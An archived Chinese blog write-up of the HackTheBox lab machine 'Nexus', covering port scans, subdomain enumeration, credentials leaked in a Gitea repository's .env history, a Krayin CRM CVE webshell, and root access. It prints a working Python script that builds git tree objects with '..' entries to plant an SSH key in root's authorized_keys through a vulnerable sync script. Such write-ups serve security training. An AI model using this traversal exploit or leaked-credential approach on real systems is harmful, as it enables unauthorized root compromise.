---
title: HTB Nexus
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/10/04/htb-nexus
published_at: '2026-10-04'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: HTB Nexus About Nexus is an easy-difficu…
license: 版权归原作者所有
content_hash: sha256:2371eaf4eefd42726b39b5b351b9e278ec62288dee97dd1bc0a3cf1787d667eb
---

> **原文标题**：HTB Nexus
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/10/04/htb-nexus>
> **发布日期**：2026-10-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年10月4日2026年10月4日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# HTB Nexus

## About

`Nexus` is an easy-difficulty Linux machine that features an exposed Gitea repository leaking credentials and a job posting that reveals valid usernames. The leaked credentials provide access to `Krayin CRM`, which is vulnerable to `CVE-2026-38526`, leading to a shell as `www-data`. Further enumeration of the `Krayin CRM` configuration files reveals additional credentials that allow `SSH` access. Service enumeration reveals a `Gitea` template sync service vulnerable to directory traversal, which is leveraged to gain a shell as `root`.

## 信息收集

端口扫描：

```bash
sudo nmap --min-rate 10000 -p- -Pn 10.129.234.54
(kali㉿kali)-[~/Desktop]
└─$ sudo nmap --min-rate 1000 -p- -Pn 10.129.234.54
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-28 09:45 +0800
Nmap scan report for 10.129.234.54
Host is up (0.38s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 72.84 seconds
```

对于TCP端口的详细信息扫描：

```bash
sudo nmap -sT -sC -sV -O -p22,80,9001 10.129.234.54

 sudo nmap -sT -sC -sV -O -p22,80,9001 10.129.234.54
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-28 09:46 +0800
Nmap scan report for 10.129.234.54
Host is up (0.52s latency).

PORT     STATE  SERVICE    VERSION
22/tcp   open   ssh        OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp   open   http       nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://nexus.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
9001/tcp closed tor-orport
Device type: general purpose
Running: Linux 5.X
OS CPE: cpe:/o:linux:linux_kernel:5
OS details: Linux 5.0 - 5.14
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 36.98 seconds
```

可以看出这是一台linux靶机，是Unutun定制，版本大致已经给出，然后暴露了重定向：

nexus.htb

在/etc/hosts添加记录，最有价值的是80端口暴露的Web服务。

查看一下UDP扫描：

```bash
sudo nmap -sU --top-ports 100 -Pn 10.129.234.54
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sU --top-ports 100 -Pn 10.129.234.54
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-28 09:53 +0800
Nmap scan report for nexus.htb (10.129.234.54)
Host is up (0.60s latency).
Not shown: 99 closed udp ports (port-unreach)
PORT   STATE         SERVICE
68/udp open|filtered dhcpc

Nmap done: 1 IP address (1 host up) scanned in 106.12 seconds
```

dchp是分配ip的一个协议服务。

顺便漏洞脚本扫描一下吧：

```bash
sudo nmap --script=vuln -p22,80 10.129.234.54
```

我们去80端口查看一下吧：

![image-20260928095715854](./images/02.webp)

As we can see this on the web

![image-20260928100356433](./images/03.webp)

hiring,**“Hiring”** 的中文意思是 **“招聘”**、**“雇佣”** 或 **“录用”**。它通常指企业或组织寻找、面试并招募新员工的过程

[[email protected]](/cdn-cgi/l/email-protection)

我们来进行目录扫描吧：

```bash
gobuster dir -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt -u http://nexus.htb -t 64
```

![image-20260928103710742](./images/04.webp)

没有欸。

进行子域名扫描：

```bash
sudo gobuster vhost -u 10.129.234.54 --domain nexus.htb --append-domain -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -a 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36' -H 'Accept-Language: zh-CN' -t 64
```

![image-20260928103111345](./images/05.webp)

一会之后

![image-20260928103639746](./images/06.webp)

那就是git.nexus.htb了，加入/etc/hosts.

直接上目录爆破要好一点：

![image-20260928104421133](./images/07.webp)

来看看git.nexus.htb:

![image-20260928105304074](./images/08.webp)

Gitea

![image-20260928105350602](./images/09.webp)

.env文件：

```bash
PP_NAME='Krayin CRM'
APP_ENV=local
APP_KEY=
APP_DEBUG=true
APP_URL=http://billing.nexus.htb
APP_TIMEZONE=Asia/Kolkata
APP_LOCALE=en
APP_CURRENCY=USD
VITE_HOST=
VITE_PORT=
LOG_CHANNEL=stack
LOG_LEVEL=debug
DB_CONNECTION=mysql
DB_HOST=krayin-mysql
DB_PORT=3306
DB_DATABASE=krayin
DB_USERNAME=krayin
DB_PASSWORD=
DB_PREFIX=
BROADCAST_DRIVER=log
CACHE_DRIVER=file
QUEUE_CONNECTION=sync
SESSION_DRIVER=file
SESSION_LIFETIME=120
MEMCACHED_HOST=127.0.0.1
REDIS_HOST=127.0.0.1
REDIS_PASSWORD=null
REDIS_PORT=6379
MAIL_MAILER=smtp
MAIL_HOST=mailhog
MAIL_PORT=1025
MAIL_USERNAME=null
MAIL_PASSWORD=null
MAIL_ENCRYPTION=null
[email protected]
MAIL_FROM_NAME="${APP_NAME}"
MAIL_DOMAIN=webkul.com
MAIL_RECEIVER_DRIVER=sendgrid
IMAP_HOST=imap.nexus.htb
IMAP_PORT=993
IMAP_ENCRYPTION=ssl
IMAP_VALIDATE_CERT=true
IMAP_USERNAME=username1
IMAP_PASSWORD=password1
AWS_ACCESS_KEY_ID=
AWS_SECRET_ACCESS_KEY=
AWS_DEFAULT_REGION=us-east-1
AWS_BUCKET=
PUSHER_APP_ID=
PUSHER_APP_KEY=
PUSHER_APP_SECRET=
PUSHER_APP_CLUSTER=mt1
MIX_PUSHER_APP_KEY="${PUSHER_APP_KEY}"
MIX_PUSHER_APP_CLUSTER="${PUSHER_APP_CLUSTER}"
```

billing.nexus.htb

IMAP_HOST=imap.nexus.htb

IMAP_USERNAME=username1
IMAP_PASSWORD=password1

docker文件：

```bash
ersion: '3.1'

services:
  krayin-app:
    image: webkul/krayin:latest
    ports:
      - "80:80"
    depends_on:
      - krayin-mysql
    volumes:
      - ./storage:/var/www/html/storage
    environment:
      APP_NAME: "Krayin CRM"
      APP_ENV: local
      APP_DEBUG: "true"
      APP_URL: http://test.htb
      APP_TIMEZONE: Asia/Kolkata
      APP_LOCALE: en
      APP_CURRENCY: USD
      DB_CONNECTION: mysql
      DB_HOST: krayin-mysql
      DB_PORT: 3306
      DB_DATABASE: krayin
      DB_USERNAME: krayin
      DB_PASSWORD: ${DB_PASSWORD}
    restart: unless-stopped

  krayin-mysql:
    image: mysql:8.0
    command: --default-authentication-plugin=mysql_native_password
    environment:
      MYSQL_DATABASE: krayin
      MYSQL_USER: krayin
      MYSQL_PASSWORD: ${DB_PASSWORD}
      MYSQL_ROOT_PASSWORD: ${DB_ROOT_PASSWORD}
    volumes:
      - dbvolume:/var/lib/mysql
    restart: unless-stopped

  krayin-phpmyadmin:
    image: phpmyadmin:latest
    ports:
      - "8080:80"
    environment:
      PMA_HOST: krayin-mysql
      PMA_USER: krayin
      PMA_PASSWORD: ${DB_PASSWORD}
    restart: unless-stopped

volumes:
  dbvolume:
```

http://test.htb

查看先前提交的git版本env：

```bash
APP_NAME='Krayin CRM'
APP_ENV=local
APP_KEY=
APP_DEBUG=true
APP_URL=http://nexus.htb
APP_TIMEZONE=Asia/Kolkata
APP_LOCALE=en
APP_CURRENCY=USD
VITE_HOST=
VITE_PORT=
LOG_CHANNEL=stack
LOG_LEVEL=debug
DB_CONNECTION=mysql
DB_HOST=krayin-mysql
DB_PORT=3306
DB_DATABASE=krayin
DB_USERNAME=krayin
DB_PASSWORD=N27xh!!2ucY04
DB_PREFIX=
BROADCAST_DRIVER=log
CACHE_DRIVER=file
QUEUE_CONNECTION=sync
SESSION_DRIVER=file
SESSION_LIFETIME=120
MEMCACHED_HOST=127.0.0.1
REDIS_HOST=127.0.0.1
REDIS_PASSWORD=null
REDIS_PORT=6379
MAIL_MAILER=smtp
MAIL_HOST=mailhog
MAIL_PORT=1025
MAIL_USERNAME=null
MAIL_PASSWORD=null
MAIL_ENCRYPTION=null
[email protected]
MAIL_FROM_NAME="${APP_NAME}"
MAIL_DOMAIN=webkul.com
MAIL_RECEIVER_DRIVER=sendgrid
IMAP_HOST=imap.nexus.htb
IMAP_PORT=993
IMAP_ENCRYPTION=ssl
IMAP_VALIDATE_CERT=true
IMAP_USERNAME=username1
IMAP_PASSWORD=password1
AWS_ACCESS_KEY_ID=
AWS_SECRET_ACCESS_KEY=
AWS_DEFAULT_REGION=us-east-1
AWS_BUCKET=
PUSHER_APP_ID=
PUSHER_APP_KEY=
PUSHER_APP_SECRET=
PUSHER_APP_CLUSTER=mt1
MIX_PUSHER_APP_KEY="${PUSHER_APP_KEY}"
MIX_PUSHER_APP_CLUSTER="${PUSHER_APP_CLUSTER}"
```

DB_DATABASE=krayin
DB_USERNAME=krayin
DB_PASSWORD=N27xh!!2ucY04

这些都是内网的服务，

![image-20260928200836874](./images/10.webp)

![image-20260928202820820](./images/11.webp)

Krayin CRM

Krayin CRM是一款免费且开源的CRM系统。它基于Laravel框架开发，专门用于客户管理、潜在客户管理以及销售流程的管控。

在docker文件当中得知版本为3.1

document里面没有什么内容。

![image-20260929090742224](./images/12.webp)

laravel是邮件服务的前缀。

/jones指向一位用户。

![image-20260929091630004](./images/13.webp)

在代码变更记录中发现了新东西：

![image-20260929091912535](./images/14.webp)

billing.nexus.htb

添加记录，访问一下：

![image-20260929092234338](./images/15.webp)

在前面我们收集的邮箱：

```bash
[email protected]
[email protected]
```

收集到的密码：

```bash
N27xh!!2ucY04
```

最后尝试[[email protected]](/cdn-cgi/l/email-protection)/N27xh!!2ucY04成功登录。

我们查看源码我们得知版本

![image-20260929092705590](./images/16.webp)

2.2.0

接着我们去查看有无公开利用

找到了，就是CVE

![image-20261003200729369](./images/17.webp)

/storage/tinymce/ba9bbac643a546823e96fb4f75a43ac2.php

![image-20261003200852989](./images/18.webp)

![image-20261003201433497](./images/19.webp)

获得立足点shell，拿数据库面密码去登录用户jones（家目录下发现）

y27xb3ha!!74GbR

![image-20261003203532461](./images/20.webp)

查看定时任务：

```bash
ones@nexus:~$ cat /etc/crontab
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
# You can also override PATH, but by default, newer versions inherit it from the environment
#PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name command to be executed
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

没有什么值得看的。

查看权限：

![image-20261003204108820](./images/21.webp)

systemctl list-timers –all 查看哪个 systemd 定时器会触发模板同步服务

![image-20261003204416518](./images/22.webp)

![image-20261003204600271](./images/23.webp)

gitea-template-sync.time 46s前完成更新，对应的活动是gitea-template-sync.service

```bash
nes@nexus:/etc/gitea$ systemctl cat gitea-template-sync.service
# /etc/systemd/system/gitea-template-sync.service
[Unit]
Description=Sync Gitea templates
After=network-online.target

[Service]
Type=oneshot
User=root
ExecStart=/usr/bin/python3 /etc/gitea/template-sync.py
TimeoutStartSec=50s
```

查看这个文件：

```python
jones@nexus:/etc/gitea$ cat template-sync.py
import os
import sys
import json
import subprocess
import time
import urllib.request

GITEA_URL = "http://localhost:3000"
REPO_ROOT = "/var/lib/gitea/data/gitea-repositories"
STAGING_DIR = "/home/git/template-staging"
LOG_FILE = "/var/log/template-sync.log"

def log(msg):
    ts = time.strftime("%Y-%m-%d %H:%M:%S")
    line = "[%s] %s" % (ts, msg)
    print(line, flush=True)
    try:
        os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)
        with open(LOG_FILE, 'a') as f:
            f.write(line + '\n')
    except:
        pass

def load_config():
    config = {}
    for path in ['/etc/gitea/template-sync.conf', '/opt/forge/app/.env']:
        try:
            with open(path) as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith('#') and '=' in line:
                        k, v = line.split('=', 1)
                        config[k.strip()] = v.strip()
        except:
            pass
    return config

def get_token():
    cfg = load_config()
    return cfg.get('GITEA_API_TOKEN')

def get_template_repos(token):
    url = "%s/api/v1/repos/search?limit=50" % GITEA_URL
    req = urllib.request.Request(url, headers={
        'Authorization': 'token %s' % token
    })
    try:
        with urllib.request.urlopen(req) as resp:
            data = json.loads(resp.read())
            repos = data.get('data', data) if isinstance(data, dict) else data
            return [r for r in repos if r.get('template', False)]
    except Exception as e:
        log("API error: %s" % e)
        return []

def sync_template(repo_info):
    owner = repo_info['owner']['login']
    name = repo_info['name'].lower()
    bare_path = os.path.join(REPO_ROOT, owner, "%s.git" % name)
    stage_path = os.path.join(STAGING_DIR, owner, name)

    if not os.path.isdir(bare_path):
        log("  repo not found: %s" % bare_path)
        return

    # Read tree entries from the bare repository
    try:
        GIT = ['git', '-c', 'safe.directory=*']
        result = subprocess.run(
            GIT + ['ls-tree', '-r', 'HEAD'],
            cwd=bare_path,
            capture_output=True, text=True, timeout=10
        )
        if result.returncode != 0:
            log("  ls-tree failed: %s" % result.stderr.strip())
            return
    except Exception as e:
        log("  ls-tree error: %s" % e)
        return

    entries = []
    for line in result.stdout.strip().split('\n'):
        if not line:
            continue
        parts = line.split('\t', 1)
        if len(parts) != 2:
            continue
        meta, filepath = parts
        mode, objtype, objhash = meta.split()
        if objtype == 'blob':
            entries.append((mode, objhash, filepath))

    if not entries:
        log("  no files in template")
        return

    # Extract files to staging directory
    for mode, objhash, filepath in entries:
        target = os.path.join(stage_path, filepath)
        target_dir = os.path.dirname(target)

        try:
            os.makedirs(target_dir, exist_ok=True)
            GIT = ['git', '-c', 'safe.directory=*']
            cat_result = subprocess.run(
                GIT + ['cat-file', 'blob', objhash],
                cwd=bare_path,
                capture_output=True, timeout=10
            )
            if cat_result.returncode != 0:
                continue

            with open(target, 'wb') as f:
                f.write(cat_result.stdout)

            if mode == '100755':
                os.chmod(target, 0o755)
            else:
                os.chmod(target, 0o644)

            log("  synced: %s" % filepath)
        except Exception as e:
            log("  error syncing %s: %s" % (filepath, e))

def main():
    log("Template sync starting")

    token = get_token()
    if not token:
        log("No API token found")
        sys.exit(1)

    templates = get_template_repos(token)
    log("Found %d template repo(s)" % len(templates))

    for repo in templates:
        name = repo['full_name']
        log("Syncing template: %s" % name)
        sync_template(repo)

    log("Template sync complete")

if __name__ == '__main__':
    main(
```

![image-20261003212642753](./images/24.webp)

接下来尝试利用这个脚本，创建链接凭证：

```bash
ssh-keygen -t ed25519 -f /tmp/.k -N ''
```

使用jones/y27xb3ha!!74GbR登录gitea

![image-20261003215754740](./images/25.webp)

创建仓库

![image-20261003215854172](./images/26.webp)

勾选“设置仓库为模板仓库”

在kali中git clone创建的仓库

```bash
──(kali㉿kali)-[~/Desktop/CVE-2026-38526-PoC]
└─$ cd /tmp

┌──(kali㉿kali)-[/tmp]
└─$  git clone http://jones:'y27xb3ha!!74GbR'@git.nexus.htb/jones/okk.git
Cloning into 'okk'...
warning: You appear to have cloned an empty repository.

┌──(kali㉿kali)-[/tmp]
└─$ cd okk

┌──(kali㉿kali)-[/tmp/okk]
└─$ touch README.md
```

![image-20261004130206657](./images/27.webp)

创建README.md文件，然后构建恶意对象：

```bash
#!/usr/bin/env python3
import hashlib, zlib, os, subprocess, sys, time

def write_obj(data, t):
    h = ("%s %d" % (t, len(data))).encode() + b"\x00"
    s = h + data
    sha = hashlib.sha1(s).hexdigest()
    d = os.path.join(".git", "objects", sha[:2])
    os.makedirs(d, exist_ok=True)
    p = os.path.join(d, sha[2:])
    if not os.path.exists(p):
        open(p, "wb").write(zlib.compress(s))
    return sha

def entry(mode, name, sha):
    return ("%s %s" % (mode, name)).encode() + b"\x00" + bytes.fromhex(sha)

if not os.path.isdir(".git"):
    print("Run inside git repo")
    sys.exit(1)

r = subprocess.run(["cat", "/tmp/.k.pub"], capture_output=True, text=True)
if r.returncode != 0:
    print("ssh-keygen -t ed25519 -f /tmp/.k -N ''")
    sys.exit(1)

key = r.stdout.strip() + "\n"
blob = write_obj(key.encode(), "blob")
readme = write_obj(b"# Template\n", "blob")

ssh_t = write_obj(entry("100644", "authorized_keys", blob), "tree")
cur = write_obj(entry("40000", ".ssh", ssh_t), "tree")
fir = write_obj(entry("40000", "root", cur), "tree")

for i in range(4):
    fir = write_obj(entry("40000", "..", fir), "tree")

root = write_obj(entry("100644", "README.md", readme) + entry("40000", "..", fir), "tree")

ts = int(time.time())
c = "tree %s\nauthor x <x@x> %d +0000\ncommitter x <x@x> %d +0000\n\ninit\n" % (root, ts, ts)
sha = write_obj(c.encode(), "commit")

os.makedirs(os.path.join(".git", "refs", "heads"), exist_ok=True)
open(os.path.join(".git", "refs", "heads", "main"), "w").write(sha + "\n")
print("Done: " + sha)
```

运行py脚本：

```bash
┌──(kali㉿kali)-[/tmp/okk]
└─$ python3  build.py
Done: 9d1c39d637b0b25c1b337d64d492188adfb5bcfa
```

提交到git 仓库：

```bash
┌──(kali㉿kali)-[/tmp/okk]
└─$ git push -u origin main --force
warning: unable to access '../../../../../root/.gitattributes': Permission denied
warning: unable to access '../../../../../root/.ssh/.gitattributes': Permission denied
Enumerating objects: 11, done.
Counting objects: 100% (11/11), done.
Delta compression using up to 8 threads
Compressing objects: 100% (3/3), done.
Writing objects: 100% (11/11), 607 bytes | 24.00 KiB/s, done.
Total 11 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
remote: . Processing 1 references
remote: Processed 1 references in total
To http://git.nexus.htb/jones/okk.git
 * [new branch]      main -> main
branch 'main' set up to track 'origin/main'.
```

从日志当中可以看到，以及完成同步：

```bahs
cat  /var/log/template-sync.log
```

![image-20261004130359443](./images/28.webp)

登录root：

```bash
ssh -i /tmp/.k [email protected]
```

![image-20261004130442345](./images/29.webp)

## 总结

考察nmap基本功，CVE的使用，子域名枚举，ssh密钥自定义生成，铭感信息收集

[HTB Nexus](https://grrchmy.cn/2026/10/04/htb-nexus/)
<https://grrchmy.cn/2026/10/04/htb-nexus/>

作者
:   清屿

发布于
:   2026年10月4日

更新于
:   2026年10月4日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#HTB](https://grrchmy.cn/tag/htb/)
